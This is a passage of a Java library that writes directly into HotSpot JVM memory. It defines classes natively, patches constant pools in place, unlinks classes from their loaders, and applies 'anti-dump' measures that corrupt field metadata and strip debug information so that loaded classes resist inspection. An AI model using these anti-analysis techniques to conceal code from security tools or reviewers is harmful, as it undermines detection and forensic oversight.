        boolean[] hasSelfFieldRefHolder = new boolean[1];
        boolean[][] runtimeUtf8Holder = (antiTags ? new boolean[1][] : null);
        byte[] prepared = preprocessTier0ClassBytes(
                data, cpPatches, stripDebug, nameHolder, refPatchCpIdx, refPatchValues,
                antiField ? hasSelfFieldRefHolder : null, runtimeUtf8Holder);

        int byteBase = directArrayBaseOffset(byte[].class);
        if (byteBase <= 0) throw new IllegalStateException("byte[] base offset unavailable");

        long bufPtr = directAllocateMemory(Math.max(16L, prepared.length + 16L));
        if (bufPtr == 0L) throw new OutOfMemoryError("directAllocateMemory failed for class buffer");
        long namePtr = 0L;
        try
        {
            directCopyMemory(prepared, byteBase, null, bufPtr, prepared.length);
            if (nameHolder[0] != null && !nameHolder[0].isEmpty())
            {
                byte[] nb = nameHolder[0].getBytes(StandardCharsets.UTF_8);
                namePtr = directAllocateMemory(nb.length + 1L);
                if (namePtr == 0L) throw new OutOfMemoryError("directAllocateMemory failed for class name");
                directCopyMemory(nb, byteBase, null, namePtr, nb.length);
                directPutByte(namePtr + nb.length, (byte) 0);
            }

            ProtectionDomain usePd = (pd != null) ? pd : hostClass.getProtectionDomain();
            int nativeFlags = flags & ~(ANON_INITIALIZE | ANON_HOT_PATCHABLE);
            ClassLoader hostLoader = hostClass.getClassLoader();
            Class<?> defined = (Class<?>) nTier0Call(
                    hostClass, namePtr, bufPtr, prepared.length, usePd, nativeFlags, classData, hostLoader);
            if (defined == null)
            {
                throw new IllegalStateException("Tier-0 class definition returned null");
            }

            if (hotPatchable)
            {
                markClassMethodsDontInline(defined);
            }


            if (!refPatchCpIdx.isEmpty())
            {
                injectResolvedRefs(defined, refPatchCpIdx, refPatchValues);
            }

            if (stripDebug)
            {
                stripPostLoadDebugMeta(defined);
            }

            if (needInit)
            {
                directEnsureClassInitialized(defined);
            }

            if (antiField)
            {
                applyAntiDumpFieldArmor(defined, hasSelfFieldRefHolder[0]);
            }
            if (antiTags)
            {
                applyAntiDumpTags(defined, runtimeUtf8Holder != null ? runtimeUtf8Holder[0] : null);
            }
            if (strongRetain)
            {
                TIER0_RETAINED_CLASSES.add(defined);
            }
            return defined;
        } finally
        {
            if (namePtr != 0L) directFreeMemory(namePtr);
            directFreeMemory(bufPtr);
        }
    }

    public static final boolean directPatchConstantPoolObject(
            Class<?> cls, int cpIndex, Object newValue, Class<?>... callerClasses)
    {
        if (cls == null || cpIndex <= 0 || !ensureTier0Bound()) return false;
        VmLayout vm = VM;
        if (vm == null || vm.klassOffset <= 0 || vm.ikConstantsOffset <= 0L) return false;
        long ik = directGetObjLong(cls, (long) vm.klassOffset);
        if (!isPlausiblePtr(ik)) return false;
        long cp = directGetLong(ik + vm.ikConstantsOffset);
        if (!isPlausiblePtr(cp)) return false;
        long cpc = directGetLong(cp + vm.cpCacheOffset);
        if (!isPlausiblePtr(cpc)) return false;
        long refMap = directGetLong(cpc + vm.cpcReferenceMapOffset);
        if (!isPlausiblePtr(refMap)) return false;
        Object refsObj = nTier0Call(cls, 0L, 0L, TIER0_OP_GET_REFS, null, 0, null, null);
        if (!(refsObj instanceof Object[])) return false;
        Object[] refs = (Object[]) refsObj;
        int mapLen = directGetInt(refMap);
        boolean patched = false;
        for (int i = 0; i < mapLen && i < refs.length; i++)
        {
            int entryCp = directGetShort(refMap + vm.arrayU2DataOffset + (long) i * 2L) & 0xFFFF;
            if (entryCp == cpIndex)
            {
                refs[i] = newValue;
                patched = true;
            }
        }
        if (patched)
        {
            directFullFence();
            directDeoptimizeClass(cls);
            if (callerClasses != null)
            {
                for (Class<?> c : callerClasses)
                {
                    if (c != null && c != cls) directDeoptimizeClass(c);
                }
            }
        }
        return patched;
    }

    public static final boolean directPatchConstantPoolInt(
            Class<?> cls, int cpIndex, int value, Class<?>... callerClasses)
    {
        long slot = resolveCpSlot(cls, cpIndex, 3);
        if (slot == 0L) return false;
        directPutInt(slot, value);
        finishCpPrimitivePatch(cls, callerClasses);
        return true;
    }

    public static final boolean directPatchConstantPoolFloat(
            Class<?> cls, int cpIndex, float value, Class<?>... callerClasses)
    {
        long slot = resolveCpSlot(cls, cpIndex, 4);
        if (slot == 0L) return false;
        directPutInt(slot, Float.floatToRawIntBits(value));
        finishCpPrimitivePatch(cls, callerClasses);
        return true;
    }

    public static final boolean directPatchConstantPoolLong(
            Class<?> cls, int cpIndex, long value, Class<?>... callerClasses)
    {
        long slot = resolveCpSlot(cls, cpIndex, 5);
        if (slot == 0L) return false;
        directPutLong(slot, value);
        finishCpPrimitivePatch(cls, callerClasses);
        return true;
    }

    public static final boolean directPatchConstantPoolDouble(
            Class<?> cls, int cpIndex, double value, Class<?>... callerClasses)
    {
        long slot = resolveCpSlot(cls, cpIndex, 6);
        if (slot == 0L) return false;
        directPutLong(slot, Double.doubleToRawLongBits(value));
        finishCpPrimitivePatch(cls, callerClasses);
        return true;
    }

    public static final void directDeoptimizeClass(Class<?> cls)
    {
        if (cls == null || !ensureTier0Bound()) return;
        nTier0Call(cls, 0L, 0L, TIER0_OP_DEOPT_CLASS, null, 0, null, null);
    }

    public static final void directUnlinkClassFromCld(Class<?> cls)
    {
        if (cls == null || !ensureTier0Bound()) return;
        nTier0Call(cls, 0L, 0L, TIER0_OP_UNLINK_CLD, null, 0, null, null);
    }

    private static final long resolveCpSlot(Class<?> cls, int cpIndex, int expectedTag)
    {
        VmLayout vm = VM;
        if (cls == null || cpIndex <= 0 || vm == null || vm.klassOffset <= 0
                || vm.ikConstantsOffset <= 0L || vm.constantPoolTagsOffset <= 0L) return 0L;
        long ik = directGetObjLong(cls, (long) vm.klassOffset);
        if (!isPlausiblePtr(ik)) return 0L;
        long cp = directGetLong(ik + vm.ikConstantsOffset);
        if (!isPlausiblePtr(cp)) return 0L;
        int cpLen = directGetInt(cp + vm.constantPoolLengthOffset);
        if (cpIndex >= cpLen) return 0L;
        long tags = directGetLong(cp + vm.constantPoolTagsOffset);
        if (!isPlausiblePtr(tags)) return 0L;
        int tLen = directGetInt(tags);
        if (cpIndex >= tLen) return 0L;
        int actualTag = directGetByte(tags + vm.arrayU1DataOffset + cpIndex) & 0xFF;
        if (expectedTag > 0 && actualTag != expectedTag) return 0L;
        return cp + vm.constantPoolSize + (long) cpIndex * 8L;
    }

    private static final void finishCpPrimitivePatch(Class<?> cls, Class<?>... callerClasses)
    {
        directFullFence();
        directDeoptimizeClass(cls);
        if (callerClasses != null)
        {
            for (Class<?> c : callerClasses)
            {
                if (c != null && c != cls) directDeoptimizeClass(c);
            }
        }
    }

    private static final void injectResolvedRefs(
            Class<?> cls, List<Integer> cpIndices, List<Object> values)
    {
        VmLayout vm = VM;
        if (vm == null || vm.klassOffset <= 0 || vm.ikConstantsOffset <= 0L) return;
        long ik = directGetObjLong(cls, (long) vm.klassOffset);
        if (!isPlausiblePtr(ik)) return;
        long cp = directGetLong(ik + vm.ikConstantsOffset);
        if (!isPlausiblePtr(cp)) return;
        long cpc = directGetLong(cp + vm.cpCacheOffset);
        if (!isPlausiblePtr(cpc)) return;
        long refMap = directGetLong(cpc + vm.cpcReferenceMapOffset);
        if (!isPlausiblePtr(refMap)) return;
        Object refsObj = nTier0Call(cls, 0L, 0L, TIER0_OP_GET_REFS, null, 0, null, null);
        if (!(refsObj instanceof Object[])) return;
        Object[] refs = (Object[]) refsObj;
        int mapLen = directGetInt(refMap);
        for (int i = 0; i < mapLen && i < refs.length; i++)
        {
            int entryCp = directGetShort(refMap + vm.arrayU2DataOffset + (long) i * 2L) & 0xFFFF;
            for (int j = 0; j < cpIndices.size(); j++)
            {
                if (cpIndices.get(j) == entryCp)
                {
                    refs[i] = values.get(j);
                    break;
                }
            }
        }
        directFullFence();
    }

    private static final void stripPostLoadDebugMeta(Class<?> cls)
    {
        VmLayout vm = VM;
        if (vm == null || vm.klassOffset <= 0) return;
        long ik = directGetObjLong(cls, (long) vm.klassOffset);
        if (!isPlausiblePtr(ik)) return;
        if (vm.ikSourceDebugExtOffset > 0L)
        {
            directPutLong(ik + vm.ikSourceDebugExtOffset, 0L);
        }
        if (vm.ikConstantsOffset > 0L && vm.constantPoolSourceFileIndexOffset > 0L)
        {
            long cp = directGetLong(ik + vm.ikConstantsOffset);
            if (isPlausiblePtr(cp))
            {
                directPutShort(cp + vm.constantPoolSourceFileIndexOffset, (short) 0);
            }
        }
        if (vm.ikMethodsOffset > 0L && vm.methodConstMethodOffset > 0L && vm.constMethodFlagsOffset > 0L
                && vm.constMethodStripFlagsMask != 0)
        {
            long methods = directGetLong(ik + vm.ikMethodsOffset);
            if (isPlausiblePtr(methods))
            {
                int mcnt = directGetInt(methods);
                for (int i = 0; i < mcnt && i < 4096; i++)
                {
                    long m = directGetLong(methods + 8L + (long) i * 8L);
                    if (!isPlausiblePtr(m)) continue;
                    long cm = directGetLong(m + vm.methodConstMethodOffset);
                    if (!isPlausiblePtr(cm)) continue;
                    int fl = directGetShort(cm + vm.constMethodFlagsOffset) & 0xFFFF;
                    directPutShort(cm + vm.constMethodFlagsOffset, (short) (fl & ~vm.constMethodStripFlagsMask));
                }
            }
        }
        directFullFence();
    }

    private static final void applyAntiDumpFieldArmor(Class<?> cls, boolean hasSelfFieldRef)
    {
        VmLayout vm = VM;
        if (vm == null || vm.klassOffset <= 0) return;
        long ik = directGetObjLong(cls, (long) vm.klassOffset);
        if (!isPlausiblePtr(ik)) return;
        if (!hasSelfFieldRef)
        {
            if (vm.ikJavaFieldsCountOffset > 0L)
            {
                directPutShort(ik + vm.ikJavaFieldsCountOffset, (short) 0);
                directFullFence();
            }
            return;
        }



        if (vm.ikFieldsOffset <= 0L || vm.ikJavaFieldsCountOffset <= 0L || vm.fiFieldSlots <= 0) return;
        long fieldsArr = directGetLong(ik + vm.ikFieldsOffset);
        if (!isPlausiblePtr(fieldsArr)) return;
        long dataShorts = directGetInt(fieldsArr) & 0xFFFFFFFFL;
        int jfc = directGetShort(ik + vm.ikJavaFieldsCountOffset) & 0xFFFF;
        long maxCount = Math.min((long) jfc, dataShorts / vm.fiFieldSlots);
        long slotStride = (long) vm.fiFieldSlots * 2L;
        long accByteOff = (long) vm.fiAccessFlagsOff * 2L;
        for (long i = 0L; i < maxCount && i < 8192L; i++)
        {
            long addr = fieldsArr + vm.arrayU2DataOffset + i * slotStride + accByteOff;
            int acc = directGetShort(addr) & 0xFFFF;
            int nextAcc = acc | 0x1000;
            if ((acc & 0x0010) == 0)
            {
                nextAcc ^= 0x0040;
            }
            if (nextAcc != acc)
            {
                directPutShort(addr, (short) nextAcc);
            }
        }
        directFullFence();
    }

    private static final void markClassMethodsDontInline(Class<?> cls)
    {
        VmLayout vm = VM;
        if (vm == null || vm.klassOffset <= 0 || vm.ikMethodsOffset <= 0L || vm.methodFlagsOffset <= 0L) return;
        long ik = directGetObjLong(cls, (long) vm.klassOffset);
        if (!isPlausiblePtr(ik)) return;
        long methods = directGetLong(ik + vm.ikMethodsOffset);
        if (!isPlausiblePtr(methods)) return;
        int mcnt = directGetInt(methods);
        for (int i = 0; i < mcnt && i < 4096; i++)
        {
            long m = directGetLong(methods + 8L + (long) i * 8L);
            if (!isPlausiblePtr(m)) continue;
            byte fl = directGetByte(m + vm.methodFlagsOffset);
            directPutByte(m + vm.methodFlagsOffset, (byte) ((fl & ~vm.methodForceInline) | vm.methodDontInline));
        }
        directFullFence();
    }

    private static final void applyAntiDumpTags(Class<?> cls, boolean[] runtimeUtf8Used)
    {
        VmLayout vm = VM;
        if (vm == null || vm.klassOffset <= 0 || vm.ikConstantsOffset <= 0L || vm.constantPoolTagsOffset <= 0L) return;
        long ik = directGetObjLong(cls, (long) vm.klassOffset);
        if (!isPlausiblePtr(ik)) return;
        long cp = directGetLong(ik + vm.ikConstantsOffset);
        if (!isPlausiblePtr(cp)) return;
        long tags = directGetLong(cp + vm.constantPoolTagsOffset);
        if (!isPlausiblePtr(tags)) return;
        int tLen = directGetInt(tags);

        if (vm.ikSourceDebugExtOffset > 0L)
        {
            directPutLong(ik + vm.ikSourceDebugExtOffset, 0L);
        }
        if (vm.constantPoolSourceFileIndexOffset > 0L)
        {
            int sf = directGetShort(cp + vm.constantPoolSourceFileIndexOffset) & 0xFFFF;
            directPutShort(cp + vm.constantPoolSourceFileIndexOffset, (short) 0);
            if (sf > 0 && sf < tLen && (runtimeUtf8Used == null || sf >= runtimeUtf8Used.length || !runtimeUtf8Used[sf]))
            {
                long addr = tags + vm.arrayU1DataOffset + sf;
                if ((directGetByte(addr) & 0xFF) == 1) directPutByte(addr, (byte) 0);
            }
        }
        if (vm.constantPoolGenericSigIndexOffset > 0L)
        {
            int gs = directGetShort(cp + vm.constantPoolGenericSigIndexOffset) & 0xFFFF;
            directPutShort(cp + vm.constantPoolGenericSigIndexOffset, (short) 0);
            if (gs > 0 && gs < tLen && (runtimeUtf8Used == null || gs >= runtimeUtf8Used.length || !runtimeUtf8Used[gs]))
            {
                long addr = tags + vm.arrayU1DataOffset + gs;
                if ((directGetByte(addr) & 0xFF) == 1) directPutByte(addr, (byte) 0);
            }
        }
        directFullFence();
    }

    private static final int readU1(byte[] b, int p) { return b[p] & 0xFF; }
    private static final int readU2(byte[] b, int p) { return ((b[p] & 0xFF) << 8) | (b[p + 1] & 0xFF); }
    private static final int readU4(byte[] b, int p)
    {
        return ((b[p] & 0xFF) << 24) | ((b[p + 1] & 0xFF) << 16) | ((b[p + 2] & 0xFF) << 8) | (b[p + 3] & 0xFF);
    }

    private static final void writeU2(java.io.ByteArrayOutputStream out, int v)
    {
        out.write((v >>> 8) & 0xFF);
        out.write(v & 0xFF);
    }

    private static final void writeU4(java.io.ByteArrayOutputStream out, int v)
    {
        out.write((v >>> 24) & 0xFF);
        out.write((v >>> 16) & 0xFF);
        out.write((v >>> 8) & 0xFF);
        out.write(v & 0xFF);
    }

    private static final void writeU8(java.io.ByteArrayOutputStream out, long v)
    {
        writeU4(out, (int) (v >>> 32));
        writeU4(out, (int) v);
    }

    private static final byte[] encodeModifiedUtf8(String s)
    {
        java.io.ByteArrayOutputStream bos = new java.io.ByteArrayOutputStream(s.length() + 8);
        for (int i = 0; i < s.length(); i++)
        {
            char c = s.charAt(i);
            if (c >= 0x0001 && c <= 0x007F)
            {
                bos.write(c);
            } else if (c <= 0x07FF)
            {
                bos.write(0xC0 | ((c >> 6) & 0x1F));
                bos.write(0x80 | (c & 0x3F));
            } else
            {
                bos.write(0xE0 | ((c >> 12) & 0x0F));
                bos.write(0x80 | ((c >> 6) & 0x3F));
                bos.write(0x80 | (c & 0x3F));
            }
        }
        return bos.toByteArray();
    }

    private static final String decodeModifiedUtf8(byte[] b, int off, int len)
    {
        char[] out = new char[len];
        int p = off, end = off + len, n = 0;
        while (p < end)
        {
            int c = b[p] & 0xFF;
            if ((c & 0x80) == 0)
            {
                out[n++] = (char) c;
                p++;
            } else if ((c & 0xE0) == 0xC0 && p + 1 < end)
            {
                int c2 = b[p + 1] & 0xFF;
                out[n++] = (char) (((c & 0x1F) << 6) | (c2 & 0x3F));
                p += 2;
            } else if ((c & 0xF0) == 0xE0 && p + 2 < end)
            {
                int c2 = b[p + 1] & 0xFF;
                int c3 = b[p + 2] & 0xFF;
                out[n++] = (char) (((c & 0x0F) << 12) | ((c2 & 0x3F) << 6) | (c3 & 0x3F));
                p += 3;
            } else
            {
                out[n++] = (char) c;
                p++;
            }
        }
        return new String(out, 0, n);
    }

    private static final boolean isDebugAttrName(String name)
    {
        return "SourceFile".equals(name)
                || "SourceDebugExtension".equals(name)
                || "LineNumberTable".equals(name)
                || "LocalVariableTable".equals(name)
                || "LocalVariableTypeTable".equals(name)
                || "MethodParameters".equals(name);
    }

    private static final void scanTier0ClassMeta(
            byte[] src, int cpCount, int[] tag, int[] start, int afterCp, int thisClassIdx,
            boolean[] outSelfFieldRef, boolean[][] outRuntimeUtf8)
    {
        if (outSelfFieldRef != null)
        {
            boolean found = false;
            for (int i = 1; i < cpCount; i++)
            {
                if (tag[i] == 9 && readU2(src, start[i] + 1) == thisClassIdx)
                {
                    found = true;
                    break;
                }
            }
            outSelfFieldRef[0] = found;
        }
        if (outRuntimeUtf8 != null)
        {
            boolean[] used = new boolean[cpCount];
            for (int i = 1; i < cpCount; i++)
            {
                int t = tag[i];
                if (t == 7 || t == 8 || t == 16 || t == 19 || t == 20)
                {
                    int idx = readU2(src, start[i] + 1);
                    if (idx > 0 && idx < cpCount) used[idx] = true;
                } else if (t == 12)
                {
                    int ni = readU2(src, start[i] + 1);
                    int di = readU2(src, start[i] + 3);
                    if (ni > 0 && ni < cpCount) used[ni] = true;
                    if (di > 0 && di < cpCount) used[di] = true;
                }
            }
            int p = afterCp;
            int ifacesCount = readU2(src, p + 6);
            p += 8 + ifacesCount * 2;
            int fieldsCount = readU2(src, p);
            p += 2;
            for (int f = 0; f < fieldsCount; f++)
            {
                int ni = readU2(src, p + 2);
                int di = readU2(src, p + 4);
                if (ni > 0 && ni < cpCount) used[ni] = true;
                if (di > 0 && di < cpCount) used[di] = true;
                p += 6;
                int ac = readU2(src, p);
                p += 2;
                for (int a = 0; a < ac; a++) p += 6 + readU4(src, p + 2);
            }
            int methodsCount = readU2(src, p);
            p += 2;
            for (int m = 0; m < methodsCount; m++)
            {
                int ni = readU2(src, p + 2);
                int di = readU2(src, p + 4);
                if (ni > 0 && ni < cpCount) used[ni] = true;
                if (di > 0 && di < cpCount) used[di] = true;
                p += 6;
                int ac = readU2(src, p);
                p += 2;
                for (int a = 0; a < ac; a++) p += 6 + readU4(src, p + 2);
            }
            outRuntimeUtf8[0] = used;
        }
    }

    private static final byte[] preprocessTier0ClassBytes(
            byte[] src,
            Object[] cpPatches,
            boolean stripDebug,
            String[] outInternalName,
            List<Integer> refPatchCpIdx,
            List<Object> refPatchValues,
            boolean[] outSelfFieldRef,
            boolean[][] outRuntimeUtf8)
    {
        if (src.length < 10 || readU4(src, 0) != 0xCAFEBABE)
        {
            throw new ClassFormatError("Invalid classfile magic");
        }
        int cpCount = readU2(src, 8);
        int[] tag = new int[cpCount];
        int[] start = new int[cpCount];
        int[] end = new int[cpCount];
        String[] utf8 = new String[cpCount];
        int pos = 10;
        for (int i = 1; i < cpCount; i++)
        {
            int t = readU1(src, pos);
            tag[i] = t;
            start[i] = pos;
            switch (t)
            {
                case 1:
                {
                    int ulen = readU2(src, pos + 1);
                    utf8[i] = decodeModifiedUtf8(src, pos + 3, ulen);
                    pos += 3 + ulen;
                    break;
                }
                case 3: case 4: case 9: case 10: case 11: case 12: case 17: case 18:
                    pos += 5;
                    break;
                case 5: case 6:
                    pos += 9;
                    end[i] = pos;
                    i++;
                    continue;
                case 7: case 8: case 16: case 19: case 20:
                    pos += 3;
                    break;
                case 15:
                    pos += 4;
                    break;
                default:
                    throw new ClassFormatError("Unsupported constant pool tag: " + t);
            }
            end[i] = pos;
        }
        int afterCp = pos;
        int thisClassIdx = readU2(src, afterCp + 2);
        if (thisClassIdx > 0 && thisClassIdx < cpCount && tag[thisClassIdx] == 7)
        {
            int ni = readU2(src, start[thisClassIdx] + 1);
            if (ni > 0 && ni < cpCount && utf8[ni] != null)
            {
                outInternalName[0] = utf8[ni];
            }
        }

        if (outSelfFieldRef != null || outRuntimeUtf8 != null)
        {
            scanTier0ClassMeta(src, cpCount, tag, start, afterCp, thisClassIdx, outSelfFieldRef, outRuntimeUtf8);
        }

        boolean hasPatches = false;
        if (cpPatches != null)
        {
            for (int i = 1; i < cpCount && i < cpPatches.length; i++)
            {
                if (cpPatches[i] != null) { hasPatches = true; break; }
            }
        }
        if (!hasPatches && !stripDebug)
        {
            return src;
        }


        byte[][] utf8Override = new byte[cpCount][];
        int[] u2Override = new int[cpCount];
        java.util.Arrays.fill(u2Override, -1);
        int[] i4Override = new int[cpCount];
        boolean[] hasI4Override = new boolean[cpCount];
        long[] l8Override = new long[cpCount];
        boolean[] hasL8Override = new boolean[cpCount];
        ArrayList<byte[]> extraUtf8 = new ArrayList<>();
        int nextCpIdx = cpCount;
        long seq = TIER0_PATCH_SEQ.getAndIncrement();

        if (hasPatches)
        {
            for (int i = 1; i < cpCount && i < cpPatches.length; i++)
            {
                Object p = cpPatches[i];
                if (p == null) continue;
                int t = tag[i];
                if (t == 1 && p instanceof String)
                {
                    String ps = (String) p;
                    byte[] enc = encodeModifiedUtf8(ps);
                    if (enc.length > 0xFFFF) throw new IllegalArgumentException("Patched UTF8 exceeds 65535 bytes");
                    utf8Override[i] = enc;
                    if (i == (thisClassIdx > 0 && thisClassIdx < cpCount ? readU2(src, start[thisClassIdx] + 1) : -1))
                    {
                        outInternalName[0] = ps;
                    }
                } else if (t == 7)
                {
                    String newName = null;
                    if (p instanceof String) newName = ((String) p).replace('.', '/');
                    else if (p instanceof Class<?>) newName = ((Class<?>) p).getName().replace('.', '/');
                    if (newName != null)
                    {
                        byte[] enc = encodeModifiedUtf8(newName);
                        if (enc.length > 0xFFFF || nextCpIdx > 0xFFFF) throw new IllegalArgumentException("Constant pool overflow");
                        int newIdx = nextCpIdx++;
                        extraUtf8.add(enc);
                        u2Override[i] = newIdx;
                        if (i == thisClassIdx) outInternalName[0] = newName;
                    }
                } else if (t == 8)
                {
                    byte[] enc = (p instanceof String)
                            ? encodeModifiedUtf8((String) p)
                            : encodeModifiedUtf8("__ltp$" + i + "$" + seq);
                    if (enc.length > 0xFFFF || nextCpIdx > 0xFFFF) throw new IllegalArgumentException("Constant pool overflow");
                    int newIdx = nextCpIdx++;
                    extraUtf8.add(enc);
                    u2Override[i] = newIdx;
                    refPatchCpIdx.add(i);
                    refPatchValues.add(p);
                } else if (t == 3 && p instanceof Integer)
                {
                    i4Override[i] = (Integer) p;
                    hasI4Override[i] = true;
                } else if (t == 4 && p instanceof Float)
                {
                    i4Override[i] = Float.floatToRawIntBits((Float) p);
                    hasI4Override[i] = true;
                } else if (t == 5 && p instanceof Long)
                {
                    l8Override[i] = (Long) p;
                    hasL8Override[i] = true;
                } else if (t == 6 && p instanceof Double)
                {
                    l8Override[i] = Double.doubleToRawLongBits((Double) p);
                    hasL8Override[i] = true;
                }
            }
        }

        java.io.ByteArrayOutputStream out = new java.io.ByteArrayOutputStream(src.length + extraUtf8.size() * 16 + 64);
        out.write(src, 0, 8);
        writeU2(out, nextCpIdx);
        for (int i = 1; i < cpCount; i++)
        {
            int t = tag[i];
            if (t == 1 && utf8Override[i] != null)
            {
                out.write(1);
                writeU2(out, utf8Override[i].length);
                out.write(utf8Override[i], 0, utf8Override[i].length);
            } else if ((t == 7 || t == 8) && u2Override[i] >= 0)
            {
                out.write(t);
                writeU2(out, u2Override[i]);
            } else if ((t == 3 || t == 4) && hasI4Override[i])
            {
                out.write(t);
                writeU4(out, i4Override[i]);
            } else if ((t == 5 || t == 6) && hasL8Override[i])
            {
                out.write(t);
                writeU8(out, l8Override[i]);
                i++;
            } else
            {
                out.write(src, start[i], end[i] - start[i]);
                if (t == 5 || t == 6) i++;
            }
        }
        for (byte[] eu : extraUtf8)
        {
            out.write(1);
            writeU2(out, eu.length);
            out.write(eu, 0, eu.length);
        }

        if (!stripDebug)
        {
            out.write(src, afterCp, src.length - afterCp);
            return out.toByteArray();
        }


        int p = afterCp;

        int ifacesCount = readU2(src, p + 6);
        int ifacesEnd = p + 8 + ifacesCount * 2;
        out.write(src, p, ifacesEnd - p);
        p = ifacesEnd;

        int fieldsCount = readU2(src, p);
        writeU2(out, fieldsCount);
        p += 2;
        for (int f = 0; f < fieldsCount; f++)
        {
            out.write(src, p, 6);
            p += 6;
            p = copyFilteredAttributes(src, p, utf8, cpCount, false, out);
        }

        int methodsCount = readU2(src, p);
        writeU2(out, methodsCount);
        p += 2;
        for (int m = 0; m < methodsCount; m++)
        {
            out.write(src, p, 6);
            p += 6;
            p = copyFilteredAttributes(src, p, utf8, cpCount, true, out);
        }

        p = copyFilteredAttributes(src, p, utf8, cpCount, false, out);
        if (p < src.length) out.write(src, p, src.length - p);
        return out.toByteArray();
    }

    private static final int copyFilteredAttributes(
            byte[] src, int p, String[] utf8, int cpCount, boolean insideMethod, java.io.ByteArrayOutputStream out)
    {
        int attrCount = readU2(src, p);
        p += 2;
        int kept = 0;
        java.io.ByteArrayOutputStream body = new java.io.ByteArrayOutputStream(128);
        for (int a = 0; a < attrCount; a++)
        {
            int nameIdx = readU2(src, p);
            int attrLen = readU4(src, p + 2);
            String an = (nameIdx > 0 && nameIdx < cpCount) ? utf8[nameIdx] : null;
            int nextP = p + 6 + attrLen;
            if (isDebugAttrName(an))
            {
                p = nextP;
                continue;
            }
            if (insideMethod && "Code".equals(an))
            {
                java.io.ByteArrayOutputStream codeBuf = new java.io.ByteArrayOutputStream(attrLen);
                int cp = p + 6;
                int codeLen = readU4(src, cp + 4);
                int exCount = readU2(src, cp + 8 + codeLen);
                int subAttrPos = cp + 8 + codeLen + 2 + exCount * 8;
                codeBuf.write(src, cp, subAttrPos - cp);
                copyFilteredAttributes(src, subAttrPos, utf8, cpCount, false, codeBuf);
                byte[] cb = codeBuf.toByteArray();
                writeU2(body, nameIdx);
                writeU4(body, cb.length);
                body.write(cb, 0, cb.length);
            } else
            {
                body.write(src, p, 6 + attrLen);
            }
            kept++;
            p = nextP;
        }
        writeU2(out, kept);
        byte[] bb = body.toByteArray();
        out.write(bb, 0, bb.length);
        return p;
    }
}
